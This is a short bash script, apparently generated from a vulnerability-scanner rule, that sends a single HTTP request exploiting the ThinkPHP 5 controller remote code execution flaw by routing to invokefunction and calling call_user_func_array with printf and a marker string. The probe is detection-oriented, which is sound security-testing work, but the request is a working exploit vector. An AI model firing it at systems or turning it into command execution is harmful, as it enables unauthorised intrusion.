#!/bin/bash
# Converted from pocs\thinkphp5-controller-rce.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php?s=/Index/\think\app/invokefunction&function=call_user_func_array&vars[0]=printf&vars[1][]=a29hbHIgaXMg%25%25d2F0Y2hpbmcgeW91"
